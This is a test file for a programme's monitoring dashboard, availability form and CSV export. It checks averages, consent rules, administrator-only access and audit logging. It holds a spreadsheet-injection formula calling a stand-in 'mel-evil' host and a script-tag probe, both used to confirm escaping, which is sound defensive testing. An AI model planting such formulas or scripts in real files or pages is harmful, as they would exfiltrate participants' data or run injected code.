// MEL M5: the administrator's dashboard, availability controls and CSV export.
//
// Real lib, page, server action and route handler against Postgres (fixtures
// and cleanup in _mel-world.ts). What this pins:
//   - the arithmetic: averages over those who submitted, missing never zero,
//     hidden below MIN_CELL, matched pairs only the same enrolment on the same
//     version, nobody whose consent is withdrawn or erased counted,
//   - the filters (cohort, district, zone, consent, baseline, endline),
//   - who may see and change it: administrators only, page, action and route,
//   - the export: reference and name, no phone / email / signature, formula
//     cells escaped, audited with its filters AFTER the read, GET only,
//   - the availability form: open, update, close, refusals, audit.

import { test, after } from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { needsDatabase, withClient } from "./_harness.js";
import { stubSupabaseServer, render, withAppRouter, openingTags, attr } from "./_ui.js";
import { closeAppDb, signIn, outcome, form } from "./_server-actions.js";
import { appDb } from "./_review-world.js";
import { melWorld } from "./_mel-world.js";

stubSupabaseServer();
const skip = needsDatabase();
after(async () => {
  if (!skip) await closeAppDb();
});
const Papa = createRequire(new URL("../../apps/web/package.json", import.meta.url))("papaparse") as {
  parse: (s: string, o: { header: boolean; skipEmptyLines: boolean }) => { data: Record<string, string>[]; meta: { fields: string[] } };
};
const dash = () => import("../../apps/web/src/lib/mel/dashboard.ts");
const page = () => import("../../apps/web/src/app/(authenticated)/admin/programmes/mel/page.tsx");
const actions = () => import("../../apps/web/src/app/(authenticated)/admin/programmes/mel/actions.ts");
const route = () => import("../../apps/web/src/app/api/admin/programmes/mel/export/route.ts");
const FORMULA = '=HYPERLINK("https://mel-evil.invalid/?x="&A2,"click")';
const Q = Array.from({ length: 15 }, (_, i) => `Q${i + 1}`);
const rowsOf = (enrolment: string, kind: "baseline" | "endline", value: number, version = "ascend-confidence-v1") => Q.map((question) => ({ enrolmentId: enrolment, kind, version, question, value }));

test("analyse: averages over those who answered, missing is never zero, nothing under five, pairs only on the same version", async () => {
  const { analyse, MIN_CELL, melFilter, filterQuery } = await dash();
  assert.equal(MIN_CELL, 5);

  // Nothing submitted: nothing shown, no division by zero.
  const none = analyse([]);
  assert.deepEqual([none.summary.baseline.respondents, none.summary.baseline.shown, none.summary.baseline.means.overall, none.matched.pairs], [0, false, null, 0]);

  // Four respondents: below the minimum, so no mean is given.
  const four = analyse(["a", "b", "c", "d"].flatMap((e) => rowsOf(e, "baseline", 3)));
  assert.equal(four.summary.baseline.respondents, 4);
  assert.equal(four.summary.baseline.shown, false);
  assert.equal(four.summary.baseline.means.overall, null);
  assert.ok(Object.values(four.summary.baseline.means.questions).every((v) => v === null));

  // Five baselines of 3, six endlines (one with no baseline), five of the endlines pair up: Q1 is 5, the rest 4.
  const five = ["a", "b", "c", "d", "e"];
  const answers = [
    ...five.flatMap((e) => rowsOf(e, "baseline", 3)),
    ...five.flatMap((e) => rowsOf(e, "endline", 4).map((r) => (r.question === "Q1" ? { ...r, value: 5 } : r))),
    // Five endlines with no baseline (missing, not a zero baseline): five, so that no part of the endlines is small.
    ...["f", "f2", "f3", "f4", "f5"].flatMap((e) => rowsOf(e, "endline", 1)),
  ];
  const a = analyse(answers);
  assert.equal(a.summary.baseline.respondents, 5);
  assert.equal(a.summary.baseline.means.overall, 3);
  assert.equal(a.summary.endline.respondents, 10);
  assert.equal(a.matched.pairs, 5, "f has no baseline: not paired");
  assert.equal(a.matched.baseline.overall, 3, "her missing baseline did not pull the baseline down to zero");
  assert.equal(a.matched.endline.questions.Q1, 5);
  assert.equal(a.matched.endline.questions.Q2, 4);
  assert.ok(Math.abs(a.matched.endline.overall! - (14 * 4 + 5) / 15) < 1e-9, "the matched endline is over the paired participants only, not f's 1s");
  assert.ok(Math.abs(a.summary.endline.means.overall! - (5 * ((14 * 4 + 5) / 15) + 5) / 10) < 1e-9, "the endline average is over all ten who answered");
  assert.equal(a.matched.baseline.sections.A, 3);

  // With f alone on the endline only, the endline average would be one subtraction from her answers (plan 13.4).
  const alone = analyse(answers.filter((r) => !/^f[2-5]$/.test(r.enrolmentId)));
  assert.deepEqual([alone.summary.baseline.withheld, alone.summary.endline.withheld, alone.matched.withheld], [null, "part", null]);

  // A response on another version is counted apart and never averaged, nor paired.
  const mixed = analyse([...answers, ...rowsOf("g", "baseline", 1, "ascend-confidence-v0"), ...rowsOf("g", "endline", 1, "ascend-confidence-v0")]);
  assert.equal(mixed.summary.baseline.respondents, 5);
  assert.equal(mixed.summary.baseline.otherVersion, 1);
  assert.equal(mixed.summary.baseline.means.overall, 3);
  assert.equal(mixed.matched.pairs, 5);
  const crossed = analyse([...answers, ...rowsOf("h", "baseline", 1, "ascend-confidence-v0"), ...rowsOf("h", "endline", 5)]);
  assert.equal(crossed.matched.pairs, 5, "a baseline on one version and an endline on another are not a pair");

  // A request's filter: junk is no filter, a uuid is lower-cased, the first of a repeated value wins.
  const id = "AAAAAAAA-BBBB-4CCC-8DDD-EEEEEEEEEEEE";
  const f = melFilter({ cohort: id, district: "not-a-uuid", zone: [id, "x"], consent: "verified", baseline: "submitted", endline: "bogus" });
  assert.deepEqual(f, { cohortId: id.toLowerCase(), districtId: null, zoneId: id.toLowerCase(), consent: "verified", baseline: "submitted", endline: null });
  assert.equal(filterQuery(f).toString(), `cohort=${id.toLowerCase()}&zone=${id.toLowerCase()}&consent=verified&baseline=submitted`);
});

test("the dashboard reads: states, counts, filters, and who is left out of the answers", { skip }, async () => {
  const d = await dash();
  await withClient(async (c) => {
    const x = await melWorld(c, "mel-d1");
    try {
      const place = await x.place();
      const other = await x.newCohort("other");
      const p = {
        one: await x.person("one", { profile: place.at(place.zone1) }),
        two: await x.person("two", { profile: place.at(place.zone1) }),
        three: await x.person("three", { profile: place.at(place.zone2) }),
        four: await x.person("four"),
        five: await x.person("five", { cohortId: other, profile: place.at(place.zone1) }),
        six: await x.person("six"),
        seven: await x.person("seven"),
        eight: await x.person("eight"),
      };
      await x.consent(p.one, "verified");
      await x.consent(p.two, "received");
      await x.consent(p.four, "received");
      await x.consent(p.five, "withdrawn");
      for (const k of ["six", "seven", "eight"] as const) await x.consent(p[k], "received");

      // baseline submitted: one, four (withdrawn enrolment), five (consent withdrawn), six, seven, eight. Two: a draft. Three: nothing.
      for (const k of ["one", "five", "six", "seven", "eight"] as const) await x.respond(p[k], "baseline", 3);
      await x.respond(p.four, "baseline", 5);
      // She withdrew from the programme afterwards (the database refuses a response on an enrolment that is not open).
      await c.query(`UPDATE programme_enrolments SET status = 'withdrawn', ended_on = current_date WHERE id = $1`, [p.four.enrolment]);
      await x.respond(p.two, "baseline", { Q1: 2, Q2: 2 }, false);
      // endline submitted: one, six, seven, eight, and five (consent withdrawn).
      for (const k of ["one", "six", "seven", "eight", "five"] as const) await x.respond(p[k], "endline", 4);

      const mineOnly = { cohortId: null, districtId: null, zoneId: null, consent: null, baseline: null, endline: null };
      // Ours only: the filters are by place or cohort; narrow to this world's two cohorts by running two queries.
      const mine = [...(await d.trackingRows(appDb(), { ...mineOnly, cohortId: x.cohort })), ...(await d.trackingRows(appDb(), { ...mineOnly, cohortId: other }))];
      assert.equal(mine.length, 8);
      const by = (name: string) => mine.find((r) => r.name.startsWith(`${name} Person`))!;
      assert.deepEqual([by("one").consent, by("one").baseline, by("one").endline], ["verified", "submitted", "submitted"]);
      assert.deepEqual([by("two").consent, by("two").baseline, by("two").endline], ["received", "in_progress", "not_started"]);
      assert.deepEqual([by("three").consent, by("three").baseline, by("three").endline], ["none", "not_started", "not_started"]);
      assert.equal(by("four").enrolmentStatus, "withdrawn");
      assert.equal(by("five").consent, "withdrawn");
      assert.equal(by("one").district, `District ${x.t}`);
      assert.equal(by("one").zone, `Zone one ${x.t}`);
      assert.equal(by("four").district, null);
      assert.ok(by("one").baselineAt instanceof Date);
      assert.equal(by("two").baselineAt, null, "a draft has no submitted date");

      // Counts: a withdrawn enrolment is not expected to answer, so it is in neither number.
      const counts = d.countRows(mine);
      assert.equal(counts.enrolments, 8);
      assert.equal(counts.expected, 7);
      assert.deepEqual(counts.consent, { none: 1, received: 5, verified: 1, rejected: 0, withdrawn: 1, erased: 0 });
      assert.deepEqual(counts.baseline, { not_started: 1, in_progress: 1, submitted: 5 });
      assert.deepEqual(counts.endline, { not_started: 2, in_progress: 0, submitted: 5 });

      // Filters.
      const only = async (over: Partial<typeof mineOnly>) => (await d.trackingRows(appDb(), { ...mineOnly, ...over })).filter((r) => r.name.endsWith(x.t)).map((r) => r.name.split(" ")[0]).sort();
      assert.deepEqual(await only({ cohortId: other }), ["five"]);
      assert.deepEqual(await only({ zoneId: place.zone1 }), ["five", "one", "two"]);
      assert.deepEqual(await only({ zoneId: place.zone2 }), ["three"]);
      assert.deepEqual(await only({ districtId: place.district }), ["five", "one", "three", "two"]);
      assert.deepEqual(await only({ consent: "withdrawn" }), ["five"]);
      assert.deepEqual(await only({ consent: "none", cohortId: x.cohort }), ["three"]);
      assert.deepEqual(await only({ baseline: "in_progress" }), ["two"]);
      assert.deepEqual(await only({ cohortId: x.cohort, baseline: "submitted", endline: "submitted" }), ["eight", "one", "seven", "six"]);
      assert.deepEqual(await only({ cohortId: x.cohort, endline: "not_started" }), ["four", "three", "two"]);
      assert.deepEqual(await only({ cohortId: "00000000-0000-4000-8000-000000000999" }), []);

      // The answers: consent withdrawn (five) is out; a withdrawn enrolment with consent (four) is in; drafts are never in.
      const rows = (await d.submittedAnswers(appDb(), mineOnly)).filter((a) => mine.some((m) => m.enrolmentId === a.enrolmentId));
      const people = (kind: string) => new Set(rows.filter((r) => r.kind === kind).map((r) => mine.find((m) => m.enrolmentId === r.enrolmentId)!.name.split(" ")[0]));
      assert.deepEqual([...people("baseline")].sort(), ["eight", "four", "one", "seven", "six"]);
      assert.deepEqual([...people("endline")].sort(), ["eight", "one", "seven", "six"]);
      assert.ok(!rows.some((r) => r.enrolmentId === p.two.enrolment), "a draft is not data");
      assert.ok(rows.every((r) => r.value >= 1 && r.value <= 5 && r.version === "ascend-confidence-v1"));
      // The averages, narrowed to our cohort: baselines 3, 3, 3, 3 and four's 5.
      const ours = d.analyse((await d.submittedAnswers(appDb(), { ...mineOnly, cohortId: x.cohort })));
      assert.equal(ours.summary.baseline.respondents, 5);
      // Four is the only one who answered the baseline and not the endline: no average of these five (plan 13.4).
      assert.deepEqual([ours.summary.baseline.withheld, ours.summary.baseline.means.overall], ["part", null]);
      assert.equal(ours.summary.endline.respondents, 4);
      assert.equal(ours.summary.endline.shown, false, "four is under the minimum");
      assert.equal(ours.summary.endline.means.overall, null);
      assert.equal(ours.matched.pairs, 4);
      assert.equal(ours.matched.shown, false);

      // Erased consent leaves the answers out too.
      await c.query(`UPDATE consent_documents SET status = 'erased', erased_at = now() WHERE participant_id = $1`, [p.six.participant]);
      const after = d.analyse(await d.submittedAnswers(appDb(), { ...mineOnly, cohortId: x.cohort }));
      assert.equal(after.summary.baseline.respondents, 4);
      assert.equal(after.summary.baseline.shown, false);
    } finally {
      await x.finish();
    }
  });
});

test("the page: administrators only; counts, list, availability and averages as the reads say; nothing private on it", { skip }, async () => {
  const { default: Page } = await page();
  await withClient(async (c) => {
    const x = await melWorld(c, "mel-d2");
    try {
      const people = [] as Awaited<ReturnType<typeof x.person>>[];
      for (const name of ["a", "b", "c", "d", "e", "f"]) {
        const p = await x.person(name, { profile: { phone: "+91 98765 43210" } });
        await x.consent(p, "received");
        await x.respond(p, "baseline", name === "f" ? 5 : 3);
        people.push(p);
      }
      for (const p of people.slice(0, 5)) await x.respond(p, "endline", 4);
      const html = async (searchParams: Record<string, string> = {}) =>
        String(((await outcome(async () => render(withAppRouter(await Page({ searchParams: Promise.resolve(searchParams) }))))) as { value: unknown }).value);

      // Only administrators.
      for (const role of ["member", "teacher", "observer", "mentor"]) {
        signIn({ id: await x.f.user(role, `r-${role}`), role });
        assert.deepEqual(await outcome(async () => Page({ searchParams: Promise.resolve({}) })), { kind: "redirect", location: "/forbidden" }, role);
      }
      signIn(null);
      assert.equal((await outcome(async () => Page({ searchParams: Promise.resolve({}) }))).kind, "redirect");

      for (const role of ["programme_admin", "super_admin"]) {
        signIn({ id: await x.f.user(role, `adm-${role}`), role });
        const out = await html({ cohort: x.cohort });
        assert.ok(out.includes("data-counts") && out.includes("data-availability") && out.includes("data-list") && out.includes("data-results") && out.includes("data-export"), role);
        // Counts of this cohort.
        const count = (name: string) => out.match(new RegExp(`data-count="${name}"[\\s\\S]*?</div>`))![0];
        assert.ok(/data-count="enrolments"[\s\S]*?>6</.test(out));
        assert.ok(count("baseline").includes("6 of 6") && count("endline").includes("5 of 6"), count("endline"));
        // The list: one row each, in the right states, linking to the participant's own page.
        const tr = openingTags(out, "tr").filter((tg) => attr(tg, "data-enrolment-id"));
        assert.equal(tr.length, 6);
        assert.ok(tr.every((tg) => attr(tg, "data-consent") === "received" && attr(tg, "data-baseline") === "submitted"));
        assert.deepEqual(tr.map((tg) => attr(tg, "data-endline")).sort(), ["not_started", "submitted", "submitted", "submitted", "submitted", "submitted"]);
        assert.ok(out.includes(`/admin/programmes/participants/${people[0]!.participant}`));
        // Averages: one of the six answered only the baseline, so their average is hidden (plan 13.4); five endlines
        // and five pairs have no small part.
        assert.ok(/data-kind-results="baseline" data-shown="false"/.test(out) && /data-kind-results="endline" data-shown="true"/.test(out));
        assert.ok(!out.includes("3.33"), "not the baseline average of all six, (5 x 3 + 5) / 6");
        assert.ok(/data-matched[^>]*data-shown="true"/.test(out));
        // Availability: one form per cohort and kind, both closed, posting to the action.
        const forms = openingTags(out, "form").filter((tg) => attr(tg, "data-window")?.startsWith(x.cohort));
        assert.deepEqual(forms.map((tg) => attr(tg, "data-state")).sort(), ["not_opened", "not_opened"]);
        // Nothing private: no phone, email or consent text.
        assert.ok(!out.includes("98765") && !out.includes("@example.test"), "no phone or email");
        // Export links keep the filter.
        assert.ok(out.includes(`/api/admin/programmes/mel/export?set=responses&amp;cohort=${x.cohort}`) || out.includes(`/api/admin/programmes/mel/export?set=responses&cohort=${x.cohort}`));
      }

      // Fewer than five: no average, and it says so.
      const small = await html({ cohort: x.cohort, consent: "verified" });
      assert.ok(small.includes("data-list") && !openingTags(small, "tr").some((tg) => attr(tg, "data-enrolment-id")), "no one matches");
      const notice = await html({ notice: "opened" });
      assert.ok(notice.includes('data-notice="opened"'));
      assert.ok(!(await html({ notice: "<script>alert(1)</script>" })).includes("data-notice="), "only the known notices");
    } finally {
      signIn(null);
      await x.finish();
    }
  });
});

test("the availability form: open, update, close, refuse, audit; only administrators", { skip }, async () => {
  const { setWindowAction } = await actions();
  await withClient(async (c) => {
    const x = await melWorld(c, "mel-d3");
    try {
      const pa = await x.f.user("programme_admin", "pa");
      const send = (over: Record<string, string> = {}) =>
        outcome(() => setWindowAction(form({ cohortId: x.cohort, kind: "baseline", action: "open", opensAt: "", closesAt: "", requiresConsent: "received", ...over })));
      const window = async () => (await c.query(`SELECT status, requires_consent, opens_at, closes_at FROM ascend_survey_windows WHERE cohort_id = $1 AND kind = 'baseline'`, [x.cohort])).rows[0];

      // Refused without a role: nothing written.
      for (const role of ["member", "teacher", "observer", "mentor"]) {
        signIn({ id: await x.f.user(role, `r-${role}`), role });
        assert.deepEqual(await send(), { kind: "redirect", location: "/forbidden" }, role);
      }
      signIn(null);
      assert.equal((await send()).kind, "redirect");
      assert.equal(await window(), undefined);

      signIn({ id: pa, role: "programme_admin" });
      assert.deepEqual(await send(), { kind: "redirect", location: "/admin/programmes/mel?notice=opened#availability" });
      assert.equal((await window()).status, "open");
      assert.equal((await window()).requires_consent, "received");
      // Update the dates and the consent requirement (India time): 09:30 IST is 04:00 UTC.
      await send({ opensAt: "2099-03-01T09:30", closesAt: "2099-03-31T18:00", requiresConsent: "verified" });
      const w = await window();
      assert.equal(w.requires_consent, "verified");
      assert.equal(new Date(w.opens_at).toISOString(), "2099-03-01T04:00:00.000Z");
      assert.equal(new Date(w.closes_at).toISOString(), "2099-03-31T12:30:00.000Z");
      // Refusals change nothing and say why.
      assert.deepEqual(await send({ kind: "midline" }), { kind: "redirect", location: "/admin/programmes/mel?notice=invalid#availability" });
      assert.deepEqual(await send({ closesAt: "2020-01-01T10:00" }), { kind: "redirect", location: "/admin/programmes/mel?notice=dates#availability" });
      assert.deepEqual(await send({ cohortId: "00000000-0000-4000-8000-000000000999" }), { kind: "redirect", location: "/admin/programmes/mel?notice=bad_cohort#availability" });
      assert.equal((await window()).requires_consent, "verified");
      // Close, then close again.
      assert.deepEqual(await send({ action: "close" }), { kind: "redirect", location: "/admin/programmes/mel?notice=closed#availability" });
      assert.equal((await window()).status, "closed");
      assert.deepEqual(await send({ action: "close" }), { kind: "redirect", location: "/admin/programmes/mel?notice=unchanged#availability" });
      // Closing keeps the dates and the row: nothing deleted.
      assert.equal(new Date((await window()).closes_at).toISOString(), "2099-03-31T12:30:00.000Z");

      const audit = (await c.query(`SELECT action, user_id FROM audit_log WHERE entity_type = 'ascend_survey_window' AND metadata->>'cohortId' = $1 ORDER BY created_at`, [x.cohort])).rows;
      assert.deepEqual(audit.map((a) => a.action), ["mel.window_opened", "mel.window_opened", "mel.window_closed"]);
      assert.ok(audit.every((a) => a.user_id === pa));
    } finally {
      signIn(null);
      await x.finish();
    }
  });
});

test("the export: reference and name, no phone email or signature, formulas escaped, audited with its filters, GET only", { skip }, async () => {
  const mod = await route();
  await withClient(async (c) => {
    const x = await melWorld(c, "mel-d4");
    try {
      const formulaCohort = await x.newCohort("formula", { label: FORMULA });
      const place = await x.place();
      const a = await x.person("alpha", { profile: { phone: "+91 98765 11111", ...place.at(place.zone1) } });
      const b = await x.person("bravo", { cohortId: formulaCohort, profile: { phone: "+91 98765 22222", full_name: "=1+1 Bravo" } });
      const gone = await x.person("gone");
      const none = await x.person("none");
      await x.consent(a, "verified");
      await x.consent(b, "received");
      await x.consent(gone, "withdrawn");
      await x.respond(a, "baseline", 2);
      await x.respond(a, "endline", 4);
      await x.respond(b, "baseline", 5);
      await x.respond(gone, "baseline", 1); // consent withdrawn: left out
      await x.respond(none, "baseline", { Q1: 3 }, false); // a draft: never exported
      const admin = await x.f.user("programme_admin", "pa");
      const get = (qs: string) => mod.GET(new Request(`http://x/api/admin/programmes/mel/export${qs}`));
      const parse = async (res: Response) => {
        // Buffer, not res.text(): the fetch decoder drops a byte order mark, and the file must carry one.
        const text = Buffer.from(await res.arrayBuffer()).toString("utf8");
        return { text, ...Papa.parse(text.replace(/^﻿/, ""), { header: true, skipEmptyLines: true }) };
      };

      // Only GET, and only administrators.
      assert.deepEqual(Object.keys(mod).filter((k) => /^(GET|POST|PUT|PATCH|DELETE)$/.test(k)), ["GET"]);
      for (const role of ["member", "teacher", "observer", "mentor"]) {
        signIn({ id: await x.f.user(role, `r-${role}`), role });
        assert.equal((await get("?set=responses")).status, 403, role);
      }
      signIn(null);
      assert.equal((await get("?set=responses")).status, 401);

      signIn({ id: admin, role: "programme_admin" });
      const res = await get(`?set=responses&cohort=${x.cohort}`);
      assert.equal(res.status, 200);
      assert.match(res.headers.get("content-type") ?? "", /^text\/csv/);
      assert.match(res.headers.get("content-disposition") ?? "", /attachment; filename="ascend-mel-responses\.csv"/);
      assert.equal(res.headers.get("cache-control"), "no-store");
      const r1 = await parse(res);
      assert.ok(r1.text.startsWith("﻿"), "a byte order mark for Excel");
      assert.deepEqual(r1.meta.fields, ["participant_ref", "participant_name", "cohort", "district", "zone", "questionnaire", "version", "submitted_at", ...Q]);
      // This cohort: alpha's two, nobody else (gone's consent is withdrawn, none's is a draft).
      assert.deepEqual(r1.data.map((r) => [r.participant_ref, r.questionnaire]).sort(), [[a.enrolment, "baseline"], [a.enrolment, "endline"]].sort());
      assert.equal(r1.data.find((r) => r.questionnaire === "baseline")!.Q7, "2");
      assert.equal(r1.data.find((r) => r.questionnaire === "endline")!.Q15, "4");
      assert.equal(r1.data[0]!.version, "ascend-confidence-v1");
      assert.equal(r1.data[0]!.district, `District ${x.t}`);
      assert.ok(r1.data.every((r) => r.participant_name === `alpha Person ${x.t}`), "her name beside her reference");
      for (const secret of ["98765", "@example.test", a.user, a.participant, "signer", "signature"]) assert.ok(!r1.text.includes(secret), `the file has no "${secret}"`);

      // A formula typed into a cohort's name reaches the spreadsheet as text.
      const r2 = await parse(await get(`?set=responses&cohort=${formulaCohort}`));
      assert.equal(r2.data.length, 1);
      assert.equal(r2.data[0]!.cohort, `'${FORMULA}`, "escaped with the leading apostrophe");
      assert.equal(r2.data[0]!.participant_name, "'=1+1 Bravo", "a name that starts like a formula is escaped too");
      assert.ok(r2.data.every((row) => Object.values(row).every((v) => !/^[=+\-@\t\r]/.test(v))), "no live formula");

      // The tracking set: every enrolment of the cohort, with its states, no answers.
      const t1 = await parse(await get(`?set=tracking&cohort=${x.cohort}`));
      assert.deepEqual(t1.meta.fields, ["participant_ref", "participant_name", "cohort", "district", "zone", "enrolment_status", "consent", "baseline", "baseline_submitted_at", "endline", "endline_submitted_at",
        "login_used", "attendance_present", "attendance_late", "attendance_absent", "attendance_excused", "sessions_cancelled", "tasks_done", "tasks_assigned", "tasks_reviewed", "quizzes_taken", "quizzes_passed"]);
      const byRef = new Map(t1.data.map((r) => [r.participant_ref, r]));
      assert.equal(t1.data.length, 3);
      assert.deepEqual([byRef.get(a.enrolment)!.consent, byRef.get(a.enrolment)!.baseline, byRef.get(a.enrolment)!.endline], ["verified", "submitted", "submitted"]);
      assert.deepEqual([byRef.get(gone.enrolment)!.consent, byRef.get(gone.enrolment)!.baseline], ["withdrawn", "submitted"]);
      assert.deepEqual([byRef.get(none.enrolment)!.consent, byRef.get(none.enrolment)!.baseline], ["none", "in_progress"]);
      assert.deepEqual([a, gone, none].map((p) => byRef.get(p.enrolment)!.participant_name), [`alpha Person ${x.t}`, `gone Person ${x.t}`, `none Person ${x.t}`]);
      assert.ok(!t1.text.includes("98765") && !t1.text.includes("@example.test"));
      // Filters narrow the file as they narrow the page; an unknown set is the responses.
      const t2 = await parse(await get(`?set=tracking&cohort=${x.cohort}&consent=withdrawn`));
      assert.deepEqual(t2.data.map((r) => r.participant_ref), [gone.enrolment]);
      assert.deepEqual(r1.meta.fields, (await parse(await get(`?set=nonsense&cohort=${x.cohort}`))).meta.fields);
      assert.equal((await parse(await get(`?set=responses&zone=${place.zone2}`))).data.filter((r) => r.participant_ref === a.enrolment).length, 0, "the place filter");
      assert.equal((await parse(await get(`?set=responses&zone=${place.zone1}`))).data.filter((r) => r.participant_ref === a.enrolment).length, 2);

      // Audited, with the set, the row count and the filters, and the refused calls left nothing.
      const audit = (await c.query(`SELECT metadata FROM audit_log WHERE action = 'mel.export' AND entity_type = 'ascend_mel_export' AND user_id = $1 ORDER BY created_at`, [admin])).rows.map((r) => r.metadata);
      assert.deepEqual(audit[0], { set: "responses", rows: 2, filters: { cohort: x.cohort } });
      assert.deepEqual(audit[2], { set: "tracking", rows: 3, filters: { cohort: x.cohort } });
      assert.deepEqual(audit[3], { set: "tracking", rows: 1, filters: { cohort: x.cohort, consent: "withdrawn" } });
      assert.equal(audit.length, 7, "one row per served file, none for the refused calls");
      assert.ok(audit.every((m) => !JSON.stringify(m).match(/Person|98765|@example/)), "no personal data in the audit row");
    } finally {
      signIn(null);
      await x.finish();
    }
  });
});

test("consent that is general, withdrawn, rejected later or re-given decides whose answers count, the way the questionnaire's own gate reads it", { skip }, async () => {
  const d = await dash();
  await withClient(async (c) => {
    const x = await melWorld(c, "mel-d5");
    try {
      const gen = await x.person("general");
      const regained = await x.person("regained");
      const refused = await x.person("refused");
      const nothing = await x.person("nothing");
      // general (programme_id NULL) verified consent, then everyone submitted a baseline
      await x.consent(gen, "verified", null);
      await x.consent(regained, "verified", null);
      await x.consent(refused, "verified", null);
      for (const p of [gen, regained, refused, nothing]) await x.respond(p, "baseline", 3);
      const seen = async () => {
        const rows = await d.submittedAnswers(appDb(), { cohortId: x.cohort, districtId: null, zoneId: null, consent: null, baseline: null, endline: null });
        const names = new Map((await d.trackingRows(appDb(), { cohortId: x.cohort, districtId: null, zoneId: null, consent: null, baseline: null, endline: null })).map((r) => [r.enrolmentId, r.name.split(" ")[0]]));
        return [...new Set(rows.map((r) => names.get(r.enrolmentId)!))].sort();
      };
      const states = async () => Object.fromEntries((await d.trackingRows(appDb(), { cohortId: x.cohort, districtId: null, zoneId: null, consent: null, baseline: null, endline: null })).map((r) => [r.name.split(" ")[0], r.consent]));

      // A general consent counts, as it does for the gate; no consent at all does not.
      assert.deepEqual(await states(), { general: "verified", regained: "verified", refused: "verified", nothing: "none" });
      assert.deepEqual(await seen(), ["general", "refused", "regained"]);
      const csv = await d.responseExport(appDb(), { cohortId: x.cohort, districtId: null, zoneId: null, consent: null, baseline: null, endline: null });
      assert.equal(csv.length, 3, "the export follows the same rule");

      // An administrator withdraws the general consents: the answers leave the averages and the export.
      await c.query(`UPDATE consent_documents SET status = 'withdrawn', withdrawn_at = now() WHERE participant_id = ANY($1)`, [[gen.participant, regained.participant, refused.participant]]);
      assert.deepEqual(await states(), { general: "withdrawn", regained: "withdrawn", refused: "withdrawn", nothing: "none" });
      assert.deepEqual(await seen(), []);
      assert.equal((await d.responseExport(appDb(), { cohortId: x.cohort, districtId: null, zoneId: null, consent: null, baseline: null, endline: null })).length, 0);

      // A newer form that was rejected does not bring them back; one that is received again does.
      await x.consent(refused, "rejected");
      await x.consent(regained, "received");
      assert.equal((await states()).refused, "rejected");
      assert.equal((await states()).regained, "received");
      assert.deepEqual(await seen(), ["regained"]);
    } finally {
      await x.finish();
    }
  });
});
